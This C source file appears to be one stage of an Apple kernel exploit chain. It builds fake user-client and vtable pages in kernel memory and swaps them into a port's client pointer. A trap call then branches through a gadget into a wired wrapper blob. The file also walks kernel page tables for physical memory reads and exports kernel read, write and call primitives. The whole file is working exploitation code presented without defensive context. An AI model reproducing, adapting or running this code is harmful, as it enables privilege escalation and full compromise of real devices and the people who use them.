#include "stage_native_transport.h"

#include "stage_sleep.h"

#include <limits.h>

#include "sha256.h"

#define CLIENT_PREFIX_BYTES 0xa0U
#define CLIENT_POINTER_OFFSET UINT64_C(0x68)
#define TRAP_SLOT (0xb7U * sizeof(uint64_t))
#define PAGE_MASK (BO_J72_NATIVE_PAGE_BYTES - 1U)
#define TABLE_MASK UINT64_C(0x0000fffffffff000)
#define VM_PROT_EXECUTE 0x4U

static const uint8_t EXPECTED_WRAPPER_SHA256[32] = {
    0x8d,0x77,0x0f,0x90,0xd6,0x8e,0xc4,0x66,
    0xee,0x97,0xa5,0xbb,0x65,0x13,0x07,0x7e,
    0x64,0xae,0xc2,0x76,0x1f,0x09,0xe6,0x92,
    0x84,0x3a,0x92,0x8d,0xfd,0x72,0xda,0x4c,
};
static const uint8_t EXPECTED_ROUTE_A_WRAPPER_SHA256[32] = {
    0x71,0x68,0xcd,0xff,0xb6,0x14,0xfe,0x19,
    0x78,0x49,0xd4,0xae,0x12,0x81,0x68,0x4b,
    0x23,0x29,0xfa,0x80,0x4f,0x9b,0x84,0x5a,
    0x45,0x22,0x34,0x57,0x40,0x25,0xed,0x44,
};
static const uint8_t EXPECTED_V43_CAPTURE_WRAPPER_SHA256[32] = {
    0x8c,0x91,0x40,0x2b,0x5b,0xdc,0x74,0xfc,
    0xee,0x69,0x8d,0xcb,0x5f,0x74,0xe9,0x33,
    0xdb,0xf8,0x12,0x94,0x2b,0x46,0x92,0xa9,
    0x6e,0xc3,0x42,0x40,0x40,0x81,0x75,0x89,
};

static void clear_bytes(void *pointer, size_t bytes)
{
    uint8_t *output = pointer;
    size_t index;
    if (pointer == 0) return;
    for (index = 0; index < bytes; ++index) output[index] = 0;
}

static void copy_bytes(void *output, const void *input, size_t bytes)
{
    uint8_t *destination = output;
    const uint8_t *source = input;
    size_t index;
    for (index = 0; index < bytes; ++index) destination[index] = source[index];
}

static int same_bytes(const void *first, const void *second, size_t bytes)
{
    const uint8_t *left = first;
    const uint8_t *right = second;
    size_t index;
    for (index = 0; index < bytes; ++index)
        if (left[index] != right[index]) return 0;
    return 1;
}

static int all_zero(const void *data, size_t bytes)
{
    const uint8_t *input = data;
    size_t index;
    for (index = 0; index < bytes; ++index)
        if (input[index] != 0) return 0;
    return 1;
}

static int canonical(uint64_t address)
{
    return (address >> 48) == UINT64_C(0xffff);
}

static int kernel_page(uint64_t address)
{
    return canonical(address) && (address & PAGE_MASK) == 0;
}

static int kernel_code(uint64_t address)
{
    return canonical(address) && (address & 3U) == 0;
}

static int add_ok(uint64_t left, uint64_t right, uint64_t *sum)
{
    *sum = left + right;
    return *sum >= left;
}

static int contains(uint64_t base, uint64_t bytes, uint64_t address,
    uint64_t size)
{
    uint64_t end, limit;
    return size != 0 && add_ok(address, size, &end) &&
        add_ok(base, bytes, &limit) && address >= base && end <= limit;
}

static int platform_valid(const struct bo_j72_native_platform *platform)
{
    return platform != 0 && platform->read != 0 && platform->write != 0 &&
        platform->allocate_page != 0 && platform->deallocate_page != 0 &&
        platform->protect_page != 0 && platform->wire_page != 0 &&
        platform->region_query != 0 &&
        platform->trap6 != 0 && platform->settle != 0 &&
        platform->fatal_uncertainty != 0;
}

static int sync_uncertainty(struct bo_j72_native_transport *state)
{
    if (state == 0) return 1;
    if (state->platform.fatal_uncertainty != 0 &&
        state->platform.fatal_uncertainty(state->platform.context))
        state->fatal_uncertainty = 1;
    return state->fatal_uncertainty != 0 || state->ephemeral_retained != 0;
}

int bo_j72_native_wrapper_identity(const uint8_t *wrapper, size_t bytes)
{
    struct bo_sha256 sha;
    uint8_t digest[32];
    if (wrapper == 0 ||
        (bytes != BO_J72_NATIVE_WRAPPER_BYTES && bytes != 496U &&
         bytes != 576U)) return 0;
    bo_sha256_init(&sha);
    bo_sha256_update(&sha, wrapper, bytes);
    bo_sha256_final(&sha, digest);
    if (bytes == BO_J72_NATIVE_WRAPPER_BYTES)
        return same_bytes(digest, EXPECTED_WRAPPER_SHA256, sizeof(digest));
    if (bytes == 496U)
        return same_bytes(digest, EXPECTED_ROUTE_A_WRAPPER_SHA256,
            sizeof(digest));
    return same_bytes(digest, EXPECTED_V43_CAPTURE_WRAPPER_SHA256,
        sizeof(digest));
}

static int read_chunks(struct bo_j72_native_transport *state,
    uint64_t address, void *output, size_t bytes)
{
    uint8_t *destination = output;
    size_t offset = 0;
    if (state == 0 || output == 0 || bytes == 0 || !canonical(address) ||
        address > UINT64_MAX - bytes || sync_uncertainty(state)) return 0;
    while (offset < bytes) {
        uint64_t current = address + offset;
        size_t amount = bytes - offset;
        size_t page_amount = (size_t)(BO_J72_NATIVE_PAGE_BYTES -
            (current & PAGE_MASK));
        if (amount > page_amount) amount = page_amount;
        if (!state->platform.read(state->platform.context, current,
                destination + offset, amount) || sync_uncertainty(state))
            return 0;
        offset += amount;
    }
    return 1;
}

static int write_chunks(struct bo_j72_native_transport *state,
    uint64_t address, const void *input, size_t bytes)
{
    const uint8_t *source = input;
    size_t offset = 0;
    if (state == 0 || input == 0 || bytes == 0 || !canonical(address) ||
        (address & 3U) != 0 || address > UINT64_MAX - bytes ||
        sync_uncertainty(state)) return 0;
    while (offset < bytes) {
        uint64_t current = address + offset;
        size_t amount = bytes - offset;
        size_t page_amount = (size_t)(BO_J72_NATIVE_PAGE_BYTES -
            (current & PAGE_MASK));
        if (amount > page_amount) amount = page_amount;
        if (!state->platform.write(state->platform.context, current,
                source + offset, amount) || sync_uncertainty(state)) return 0;
        offset += amount;
    }
    return 1;
}

static int read_u64(struct bo_j72_native_transport *state, uint64_t address,
    uint64_t *value)
{
    *value = 0;
    return read_chunks(state, address, value, sizeof(*value));
}

static int original_installed(struct bo_j72_native_transport *state)
{
    uint64_t current = 0;
    return state != 0 && state->config.port <=
        UINT64_MAX - CLIENT_POINTER_OFFSET &&
        read_u64(state, state->config.port + CLIENT_POINTER_OFFSET, &current) &&
        current == state->config.original_client;
}

static int region_contains(struct bo_j72_native_transport *state,
    uint64_t address, uint64_t bytes)
{
    uint64_t base = 0, size = 0;
    uint32_t current = 0, maximum = 0;
    int status;
    if (bytes == 0 || address > UINT64_MAX - bytes) return 0;
    status = state->platform.region_query(state->platform.context, address,
        &base, &size, &current, &maximum);
    (void)current;
    (void)maximum;
    return status == 1 && contains(base, size, address, bytes);
}

static int refresh_template(struct bo_j72_native_transport *state)
{
    struct bo_j72_native_client_template *template = &state->client_template;
    uint64_t vtable = 0;
    if (!canonical(state->config.original_client) ||
        !region_contains(state, state->config.original_client,
            CLIENT_PREFIX_BYTES) ||
        !read_chunks(state, state->config.original_client, template->prefix,
            sizeof(template->prefix)) ||
        !read_u64(state, state->config.original_client, &vtable) ||
        !canonical(vtable) ||
        !read_u64(state, vtable + 0x20U, &template->retain) ||
        !read_u64(state, vtable + 0x28U, &template->release) ||
        !read_u64(state, vtable + 0x38U, &template->get_meta_class) ||
        !read_u64(state, vtable + 0x48U, &template->tagged_retain) ||
        !read_u64(state, vtable + 0x50U, &template->tagged_release) ||
        !read_u64(state, vtable + 0x58U, &template->tagged_release_when) ||
        !read_u64(state, vtable + 0x290U, &template->is_inactive) ||
        !read_u64(state, vtable + 0x5c0U,
            &template->get_target_and_trap)) return 0;
    return kernel_code(template->retain) && kernel_code(template->release) &&
        kernel_code(template->get_meta_class) &&
        kernel_code(template->tagged_retain) &&
        kernel_code(template->tagged_release) &&
        kernel_code(template->tagged_release_when) &&
        kernel_code(template->is_inactive) &&
        kernel_code(template->get_target_and_trap);
}

static void put32(uint8_t *output, size_t offset, uint32_t value)
{
    unsigned index;
    for (index = 0; index < 4; ++index)
        output[offset + index] = (uint8_t)(value >> (index * 8U));
}

static void put64(uint8_t *output, size_t offset, uint64_t value)
{
    unsigned index;
    for (index = 0; index < 8; ++index)
        output[offset + index] = (uint8_t)(value >> (index * 8U));
}

static int build_fake_pages(struct bo_j72_native_transport *state,
    uint8_t client[4096], uint8_t vtable[4096], uint64_t fake_vtable,
    uint64_t wrapper, uint64_t record)
{
    const struct bo_j72_native_client_template *template =
        &state->client_template;
    if (!kernel_page(fake_vtable) || !kernel_page(record) ||
        !kernel_code(state->config.gadget) || !kernel_code(wrapper) ||
        TRAP_SLOT + sizeof(uint64_t) > BO_J72_NATIVE_PAGE_BYTES) return 0;
    clear_bytes(client, 4096);
    clear_bytes(vtable, 4096);
    copy_bytes(client, template->prefix, sizeof(template->prefix));
    put64(client, 0, fake_vtable);
    put64(client, 0x40, record);
    put64(client, 0x48, wrapper);
    put32(client, 0x9c, UINT32_C(0x100));
    put64(vtable, 0x20, template->retain);
    put64(vtable, 0x28, template->release);
    put64(vtable, 0x38, template->get_meta_class);
    put64(vtable, 0x48, template->tagged_retain);
    put64(vtable, 0x50, template->tagged_release);
    put64(vtable, 0x58, template->tagged_release_when);
    put64(vtable, 0x290, template->is_inactive);
    put64(vtable, TRAP_SLOT, state->config.gadget);
    put64(vtable, 0x5c0, template->get_target_and_trap);
    return 1;
}

static int allocate_owned_page(struct bo_j72_native_transport *state,
    uint64_t *address, uint32_t *owned)
{
    int status;
    *address = 0;
    *owned = 0;
    if (sync_uncertainty(state)) return 0;
    status = state->platform.allocate_page(state->platform.context, address);
    if (*address != 0) *owned = 1;
    if (!status || !kernel_page(*address)) {
        if (*address != 0 || sync_uncertainty(state))
            state->fatal_uncertainty = 1;
        return 0;
    }
    *owned = 1;
    ++state->page_allocations;
    return 1;
}

static int cleanup_page(struct bo_j72_native_transport *state,
    uint64_t *address, uint32_t *owned, uint32_t *wired, int executable)
{
    uint8_t zero[4096], check[4096];
    unsigned attempt, poll;
    int presence;
    if (!*owned) return 1;
    if (sync_uncertainty(state) || !kernel_page(*address)) return 0;
    if (wired != 0 && *wired) {
        if (!state->platform.wire_page(state->platform.context,
                *address, 0U)) {
            state->fatal_uncertainty = 1;
            return 0;
        }
        *wired = 0;
    }
    if (executable && !state->platform.protect_page(state->platform.context,
            *address, 3U)) {
        state->fatal_uncertainty = 1;
        return 0;
    }
    clear_bytes(zero, sizeof(zero));
    for (attempt = 0; attempt < BO_J72_NATIVE_ZERO_ATTEMPTS; ++attempt) {
        clear_bytes(check, sizeof(check));
        if (write_chunks(state, *address, zero, sizeof(zero)) &&
            read_chunks(state, *address, check, sizeof(check)) &&
            all_zero(check, sizeof(check))) break;
        if (sync_uncertainty(state)) return 0;
        ++state->zero_retries;
        state->platform.settle(state->platform.context,
            BO_J72_NATIVE_SETTLE_US);
    }
    if (attempt == BO_J72_NATIVE_ZERO_ATTEMPTS) {
        state->fatal_uncertainty = 1;
        return 0;
    }
    if (!state->platform.deallocate_page(state->platform.context, *address)) {
        state->fatal_uncertainty = 1;
        return 0;
    }
    ++state->page_deallocations;
    for (poll = 0; poll < BO_J72_NATIVE_ABSENCE_POLLS; ++poll) {
        uint64_t base = 0, bytes = 0;
        uint32_t current = 0, maximum = 0;
        ++state->absence_polls;
        presence = state->platform.region_query(state->platform.context,
            *address, &base, &bytes, &current, &maximum);
        if (presence == 0) {
            *owned = 0;
            *address = 0;
            return 1;
        }
        if (sync_uncertainty(state)) return 0;
        state->platform.settle(state->platform.context,
            BO_J72_NATIVE_SETTLE_US);
    }
    state->fatal_uncertainty = 1;
    return 0;
}

static int install_fake_pages(struct bo_j72_native_transport *state,
    uint64_t fake_client, uint64_t fake_vtable, uint64_t wrapper,
    uint64_t record)
{
    uint8_t client[4096], vtable[4096], check[4096];
    if (!build_fake_pages(state, client, vtable, fake_vtable, wrapper,
            record) ||
        !write_chunks(state, fake_vtable, vtable, sizeof(vtable)) ||
        !write_chunks(state, fake_client, client, sizeof(client)) ||
        !read_chunks(state, fake_vtable, check, sizeof(check)) ||
        !same_bytes(check, vtable, sizeof(check)) ||
        !read_chunks(state, fake_client, check, sizeof(check)) ||
        !same_bytes(check, client, sizeof(check))) return 0;
    return 1;
}

static int restore_original(struct bo_j72_native_transport *state)
{
    ++state->restore_attempts;
    if (!write_chunks(state, state->config.port + CLIENT_POINTER_OFFSET,
            &state->config.original_client,
            sizeof(state->config.original_client)) ||
        !original_installed(state)) return 0;
    ++state->restore_passes;
    return 1;
}

static int invoke_wrapper(void *opaque, uint64_t wrapper_address,
    uint64_t record_address, struct bo_j72_stage_invoke_result *result)
{
    struct bo_j72_native_transport *state = opaque;
    uint64_t fake_client = 0, fake_vtable = 0, returned = UINT64_MAX;
    uint64_t region_base = 0, region_bytes = 0;
    uint32_t current = 0, maximum = 0;
    uint32_t fake_client_owned = 0, fake_vtable_owned = 0;
    int swap_attempted = 0, restored = 0, cleanup_client, cleanup_vtable;
    if (result == 0) return 0;
    clear_bytes(result, sizeof(*result));
    result->status = UINT32_MAX;
    if (state == 0 || !state->prepared || sync_uncertainty(state) ||
        record_address != state->record_page ||
        wrapper_address < state->wrapper_page ||
        wrapper_address - state->wrapper_page >= state->config.wrapper_bytes ||
        (wrapper_address & 3U) != 0) return 0;
    /* Recheck the wired helper page immediately before the first possible
     * branch into it. A successful protect call alone is insufficient. */
    if (state->platform.region_query(state->platform.context,
            state->wrapper_page, &region_base, &region_bytes,
            &current, &maximum) != 1 ||
        !contains(region_base, region_bytes, state->wrapper_page,
            BO_J72_NATIVE_PAGE_BYTES) ||
        (current & VM_PROT_EXECUTE) == 0) return 0;
    ++state->wrapper_invocations;
    if (!original_installed(state)) {
        state->fatal_uncertainty = 1;
        return 1;
    }
    if (!allocate_owned_page(state, &fake_client, &fake_client_owned) ||
        !allocate_owned_page(state, &fake_vtable, &fake_vtable_owned) ||
        !refresh_template(state) ||
        !install_fake_pages(state, fake_client, fake_vtable, wrapper_address,
            record_address)) goto out;
    swap_attempted = 1;
    if (!write_chunks(state, state->config.port + CLIENT_POINTER_OFFSET,
            &fake_client, sizeof(fake_client))) goto out;
    {
        uint64_t installed = 0;
        if (!read_u64(state, state->config.port + CLIENT_POINTER_OFFSET,
                &installed) || installed != fake_client) goto out;
    }
    result->call_attempted = 1;
    ++state->trap_calls;
    result->transport_returned = state->platform.trap6(
        state->platform.context, &returned) && returned <= UINT32_MAX;
    result->status = (uint32_t)returned;
out:
    if (swap_attempted) {
        restored = restore_original(state);
        if (!restored) state->fatal_uncertainty = 1;
    } else {
        restored = original_installed(state);
        if (!restored) state->fatal_uncertainty = 1;
    }
    if (!restored || sync_uncertainty(state)) {
        state->ephemeral_retained = fake_client_owned || fake_vtable_owned;
        return 1;
    }
    cleanup_client = cleanup_page(state, &fake_client,
        &fake_client_owned, 0, 0);
    cleanup_vtable = cleanup_client ? cleanup_page(state, &fake_vtable,
        &fake_vtable_owned, 0, 0) : 0;
    if (!cleanup_client || !cleanup_vtable || sync_uncertainty(state)) {
        state->ephemeral_retained = fake_client_owned || fake_vtable_owned;
        state->fatal_uncertainty = 1;
        return 1;
    }
    result->trap_restored = 1;
    return 1;
}

static int physical_to_virtual(struct bo_j72_native_transport *state,
    uint64_t physical, uint64_t bytes, uint64_t *virtual_address)
{
    uint64_t offset, mapped;
    uint32_t index;
    if (!contains(state->config.physical_base, state->config.physical_bytes,
            physical, bytes)) return 0;
    for (index = 0; index < state->config.ptov_count; ++index) {
        const struct bo_j72_native_ptov_entry *entry =
            &state->config.ptov[index];
        if (entry->bytes == 0 || !canonical(entry->virtual_address) ||
            entry->physical > UINT64_MAX - entry->bytes) return 0;
        if (contains(entry->physical, entry->bytes, physical, bytes)) {
            offset = physical - entry->physical;
            if (!add_ok(entry->virtual_address, offset, &mapped) ||
                !canonical(mapped)) return 0;
            *virtual_address = mapped;
            return 1;
        }
    }
    offset = physical - state->config.physical_base;
    if (!add_ok(state->config.virtual_base, offset, &mapped) ||
        !canonical(mapped)) return 0;
    *virtual_address = mapped;
    return 1;
}

int bo_j72_native_transport_read_physical(
    struct bo_j72_native_transport *state, uint64_t physical_address,
    void *output, size_t bytes)
{
    uint64_t virtual_address;
    return state != 0 && state->prepared && output != 0 && bytes != 0 &&
        !sync_uncertainty(state) &&
        physical_to_virtual(state, physical_address, bytes,
            &virtual_address) &&
        read_chunks(state, virtual_address, output, bytes);
}

static int read_physical_u64(struct bo_j72_native_transport *state,
    uint64_t physical, uint64_t *value)
{
    uint64_t virtual_address;
    return physical_to_virtual(state, physical, sizeof(*value),
        &virtual_address) && read_u64(state, virtual_address, value);
}

static int translate_address(void *opaque, uint64_t virtual_address,
    uint64_t *physical_address)
{
    static const unsigned shifts[3] = {30U, 21U, 12U};
    static const uint64_t masks[3] = {
        UINT64_C(0xff), UINT64_C(0x1ff), UINT64_C(0x1ff),
    };
    static const uint64_t offsets[3] = {
        UINT64_C(0x3fffffff), UINT64_C(0x1fffff), UINT64_C(0xfff),
    };
    struct bo_j72_native_transport *state = opaque;
    uint64_t table, entry_address, entry, type, physical;
    unsigned level;
    if (state == 0 || physical_address == 0 ||
        !canonical(virtual_address) || sync_uncertainty(state) ||
        (state->config.cpu_ttep & PAGE_MASK) != 0 ||
        !contains(state->config.physical_base, state->config.physical_bytes,
            state->config.cpu_ttep, BO_J72_NATIVE_PAGE_BYTES)) return 0;
    table = state->config.cpu_ttep;
    for (level = 0; level < 3U; ++level) {
        uint64_t index = (virtual_address >> shifts[level]) & masks[level];
        if (!add_ok(table, index * 8U, &entry_address) ||
            !contains(state->config.physical_base,
                state->config.physical_bytes, entry_address, 8U) ||
            !read_physical_u64(state, entry_address, &entry)) return 0;
        type = entry & 3U;
        if ((level < 2U && type == 1U) || (level == 2U && type == 3U)) {
            physical = (entry & TABLE_MASK & ~offsets[level]) |
                (virtual_address & offsets[level]);
            if (!contains(state->config.physical_base,
                    state->config.physical_bytes, physical, 1U)) return 0;
            *physical_address = physical;
            return 1;
        }
        if (level == 2U || type != 3U) return 0;
        table = entry & TABLE_MASK;
        if ((table & PAGE_MASK) != 0 ||
            !contains(state->config.physical_base,
                state->config.physical_bytes, table,
                BO_J72_NATIVE_PAGE_BYTES)) return 0;
    }
    return 0;
}

static int transport_read(void *opaque, uint64_t address, void *output,
    size_t bytes)
{
    struct bo_j72_native_transport *state = opaque;
    return state != 0 && state->prepared &&
        read_chunks(state, address, output, bytes);
}

static int transport_read_physical(void *opaque, uint64_t physical_address,
    void *output, size_t bytes)
{
    return bo_j72_native_transport_read_physical(opaque, physical_address,
        output, bytes);
}

static int transport_write(void *opaque, uint64_t address, const void *input,
    size_t bytes)
{
    struct bo_j72_native_transport *state = opaque;
    return state != 0 && state->prepared &&
        write_chunks(state, address, input, bytes);
}

static int transport_zero(void *opaque, uint64_t address, uint64_t bytes)
{
    struct bo_j72_native_transport *state = opaque;
    uint8_t zero[4096];
    uint64_t offset;
    if (state == 0 || !state->prepared || bytes == 0 ||
        (bytes & PAGE_MASK) != 0 || address > UINT64_MAX - bytes ||
        sync_uncertainty(state)) return 0;
    clear_bytes(zero, sizeof(zero));
    for (offset = 0; offset < bytes; offset += BO_J72_NATIVE_PAGE_BYTES)
        if (!write_chunks(state, address + offset, zero, sizeof(zero)))
            return 0;
    return 1;
}

static int transport_region_owns(void *opaque, uint64_t address,
    uint64_t bytes)
{
    struct bo_j72_native_transport *state = opaque;
    return state != 0 && state->prepared && !sync_uncertainty(state) &&
        region_contains(state, address, bytes);
}

static int transport_present(void *opaque, uint64_t address)
{
    struct bo_j72_native_transport *state = opaque;
    uint64_t base = 0, bytes = 0;
    uint32_t current = 0, maximum = 0;
    if (state == 0 || !state->prepared || sync_uncertainty(state)) return -1;
    return state->platform.region_query(state->platform.context, address,
        &base, &bytes, &current, &maximum);
}

static int transport_uncertain(void *opaque)
{
    return sync_uncertainty(opaque);
}

int bo_j72_native_transport_init(struct bo_j72_native_transport *state,
    const struct bo_j72_native_transport_config *config,
    const struct bo_j72_native_platform *platform)
{
    uint32_t index;
    if (state == 0) return -1;
    clear_bytes(state, sizeof(*state));
    if (config == 0 || !platform_valid(platform) ||
        config->client == 0 || config->client == UINT32_MAX ||
        !canonical(config->port) || !canonical(config->original_client) ||
        !kernel_code(config->gadget) || config->physical_bytes == 0 ||
        (config->physical_base & PAGE_MASK) != 0 ||
        !canonical(config->virtual_base) ||
        (config->cpu_ttep & PAGE_MASK) != 0 ||
        config->ptov_count == 0 ||
        config->ptov_count > BO_J72_NATIVE_PTOV_MAX ||
        !bo_j72_native_wrapper_identity(config->wrapper_blob,
            config->wrapper_bytes))
        return -1;
    for (index = 0; index < config->ptov_count; ++index)
        if (config->ptov[index].bytes == 0 ||
            !canonical(config->ptov[index].virtual_address) ||
            config->ptov[index].physical >
                UINT64_MAX - config->ptov[index].bytes) return -1;
    state->config = *config;
    state->platform = *platform;
    if (sync_uncertainty(state) || !original_installed(state)) {
        clear_bytes(state, sizeof(*state));
        return -1;
    }
    state->initialized = 1;
    return 0;
}

int bo_j72_native_transport_prepare(struct bo_j72_native_transport *state)
{
    uint8_t page[4096], check[4096];
    uint64_t base = 0, bytes = 0;
    uint32_t current = 0, maximum = 0;
    int region;
    if (state == 0 || !state->initialized || state->prepared ||
        sync_uncertainty(state) || !original_installed(state)) return -1;
    if (!allocate_owned_page(state, &state->wrapper_page,
            &state->wrapper_owned) ||
        !allocate_owned_page(state, &state->record_page,
            &state->record_owned)) goto fail;
    if (state->wrapper_page == state->record_page) {
        state->fatal_uncertainty = 1;
        return -1;
    }
    clear_bytes(page, sizeof(page));
    copy_bytes(page, state->config.wrapper_blob,
        state->config.wrapper_bytes);
    if (!write_chunks(state, state->wrapper_page, page, sizeof(page)) ||
        !read_chunks(state, state->wrapper_page, check, sizeof(check)) ||
        !same_bytes(page, check, sizeof(page))) goto fail;
    /* J72 rejects mach_vm_wire on an already-RX mapping.  Wire while the
     * allocation is still RW, then tighten the mapping to RX. */
    if (!state->platform.wire_page(state->platform.context,
            state->wrapper_page, 1U)) goto fail;
    state->wrapper_wired = 1;
    if (!state->platform.protect_page(state->platform.context,
            state->wrapper_page, 5U)) goto fail;
    region = state->platform.region_query(state->platform.context,
        state->wrapper_page, &base, &bytes, &current, &maximum);
    if (region != 1 || !contains(base, bytes, state->wrapper_page,
            BO_J72_NATIVE_PAGE_BYTES) || current != 5U || maximum != 7U)
        goto fail;
    clear_bytes(page, sizeof(page));
    if (!write_chunks(state, state->record_page, page, sizeof(page)) ||
        !read_chunks(state, state->record_page, check, sizeof(check)) ||
        !all_zero(check, sizeof(check))) goto fail;
    if (!state->platform.wire_page(state->platform.context,
            state->record_page, 3U)) goto fail;
    state->record_wired = 1;
    if (!refresh_template(state) || !original_installed(state)) goto fail;
    state->prepared = 1;
    return 0;
fail:
    if (sync_uncertainty(state)) return -1;
    (void)bo_j72_native_transport_close(state);
    return -1;
}

int bo_j72_native_transport_bind(struct bo_j72_native_transport *state,
    struct bo_j72_stage_privileged_transport *transport)
{
    if (transport == 0) return -1;
    clear_bytes(transport, sizeof(*transport));
    if (state == 0 || !state->prepared || sync_uncertainty(state)) return -1;
    transport->context = state;
    transport->read = transport_read;
    transport->read_physical = transport_read_physical;
    transport->write = transport_write;
    transport->zero = transport_zero;
    transport->region_owns = transport_region_owns;
    transport->translate = translate_address;
    transport->region_present = transport_present;
    transport->invoke_wrapper = invoke_wrapper;
    transport->fatal_uncertainty = transport_uncertain;
    return 0;
}

static int sleep_original_installed(void *opaque)
{
    struct bo_j72_native_transport *state = opaque;
    return state != 0 && state->prepared && !sync_uncertainty(state) &&
        original_installed(state);
}

int bo_j72_native_transport_bind_sleep(struct bo_j72_native_transport *state,
    struct bo_j72_stage_sleep_ops *ops)
{
    if (ops == 0) return -1;
    clear_bytes(ops, sizeof(*ops));
    if (state == 0 || !state->prepared || sync_uncertainty(state) ||
        !original_installed(state)) return -1;
    ops->context = state;
    ops->original_installed = sleep_original_installed;
    ops->read_virtual = transport_read;
    ops->fatal_uncertainty = transport_uncertain;
    return 0;
}

int bo_j72_native_transport_rebind(struct bo_j72_native_transport *state,
    uint32_t client, uint64_t port, uint64_t original_client,
    const struct bo_j72_native_platform *platform)
{
    struct bo_j72_native_client_template saved_template;
    struct bo_j72_native_platform saved_platform;
    uint32_t saved_client;
    uint64_t saved_port, saved_original;
    if (state == 0 || !state->prepared || sync_uncertainty(state) ||
        !platform_valid(platform) || client == 0 || client == UINT32_MAX ||
        !canonical(port) ||
        !canonical(original_client)) return -1;
    saved_client = state->config.client;
    saved_port = state->config.port;
    saved_original = state->config.original_client;
    saved_template = state->client_template;
    saved_platform = state->platform;
    state->config.client = client;
    state->config.port = port;
    state->config.original_client = original_client;
    state->platform = *platform;
    if (!original_installed(state) || !refresh_template(state) ||
        sync_uncertainty(state)) {
        state->config.client = saved_client;
        state->config.port = saved_port;
        state->config.original_client = saved_original;
        state->client_template = saved_template;
        state->platform = saved_platform;
        return -1;
    }
    return 0;
}

int bo_j72_native_transport_close(struct bo_j72_native_transport *state)
{
    int wrapper, record;
    if (state == 0 || !state->initialized || sync_uncertainty(state) ||
        !original_installed(state)) return -1;
    state->prepared = 0;
    wrapper = cleanup_page(state, &state->wrapper_page,
        &state->wrapper_owned, &state->wrapper_wired, 1);
    record = wrapper ? cleanup_page(state, &state->record_page,
        &state->record_owned, &state->record_wired, 0) : 0;
    if (!wrapper || !record || sync_uncertainty(state) ||
        state->wrapper_owned || state->record_owned) return -1;
    return 0;
}
